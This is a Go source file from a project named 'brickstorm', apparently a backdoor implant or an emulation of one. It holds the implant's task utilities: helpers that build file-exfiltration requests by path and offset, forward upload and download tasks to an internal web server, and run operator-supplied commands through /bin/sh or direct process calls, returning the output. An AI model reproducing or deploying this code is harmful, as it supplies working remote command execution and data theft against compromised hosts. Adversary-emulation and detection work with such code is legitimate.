package task_util

import (
	"bytes"
	"encoding/json"
	"fmt"
	"brickstorm/logger"
	"brickstorm/wssotp/comms"
	"brickstorm/wssotp/pkg/exec"
	"io/ioutil"
	"net/http"
)

type FileRequest struct {
	Name string `json:"name"`
}

type ExfilRequest struct {
	Path   string `json:"path"`
	Offset int64  `json:"offset"`
}

/*
ForwardWebServerRequest

	About:
		Creats an HTTP POST request to forward to internal web server handler. Desired web server endpoint
		and any request args are supplied as parameters.
	Returns:
		Web server response string and error if any occur
*/
func ForwardWebServerRequest(serverAddress string, endpoint string, args []byte, filePath string, appendHeader string) comms.ClientMessage {
	url := fmt.Sprintf("http://%s/api/file/%s", serverAddress, endpoint)

	// initialize HTTP request
	req, err := http.NewRequest("POST", url, bytes.NewBuffer(args))
	if err != nil {
		logger.Error(fmt.Sprintf("Failed to initialize HTTP request: %s", err.Error()))
		return comms.CreateErrorResponse(err)
	}

	if endpoint == comms.DOWNLOAD_TASK {
		req.Header.Set("Content-Type", filePath)

		if appendHeader == "" {
			appendHeader = "no"
		}
		req.Header.Set("Append", appendHeader)
	} else {
		req.Header.Set("Content-Type", "application/json")
	}

	// execute HTTP POST request and read response
	client := &http.Client{}
	resp, err := client.Do(req)
	if err != nil {
		logger.Error(fmt.Sprintf("Failed to post HTTP request: %s", err.Error()))
		return comms.CreateErrorResponse(err)
	}
	defer resp.Body.Close()
	return extractWebServerResponse(resp, endpoint)
}

/*
extractWebServerResponse

	About:
		Takes the HTTP response from the web server and marshals it into ClientMessage struct.
	Returns:
		ClientMessage struct
*/
func extractWebServerResponse(resp *http.Response, endpoint string) comms.ClientMessage {
	body, err := ioutil.ReadAll(resp.Body)
	if err != nil {
		return comms.CreateErrorResponse(err)
	}

	var output comms.ClientMessage
	if err := json.Unmarshal(body, &output); err != nil {
		if endpoint == comms.UPLOAD_TASK {
			output = comms.CreateUploadResponse(body)
		} else {
			output = comms.CreateErrorResponse(err)
		}
	}
	return output
}

/*
CreateFilePostBodyJSON

	About:
		Creates and formats the JSON POST Body for a file webserver request.
	Returns:
		Byte array of the JSON POST Body
*/
func CreateFilePostBodyJSON(filePath string) []byte {
	jsonBody, _ := json.Marshal(FileRequest{Name: filePath})
	return jsonBody
}

/*
CreateExfilPostBodyJSON

	About:
		Creates and formats the JSON POST Body for a file exfil webserver request.
	Returns:
		Byte array of the JSON POST Body
*/
func CreateExfilPostBodyJSON(filePath string, offset int) []byte {
	jsonBody, _ := json.Marshal(ExfilRequest{Path: filePath, Offset: int64(offset)})
	return jsonBody
}

/*
ForwardCmdExec

	About:
		Calls the corresponding command exec function (either shell command using /bin/sh or direct process call) and returns
		the output.
	Returns:
		ClientMessage struct
*/
func ForwardCmdExec(cmdStr string, execType int) comms.ClientMessage {
	var err error
	var output string
	if execType == comms.SHELL_EXEC_CODE {
		output, err = exec.RunShellCommand(cmdStr)
	} else {
		output, err = exec.RunCommandNoContext(cmdStr)
	}

	// wrap output in ClientMessage struct
	if err != nil {
		return comms.CreateErrorResponse(err)
	}
	return comms.CreateTaskResponse(output)
}
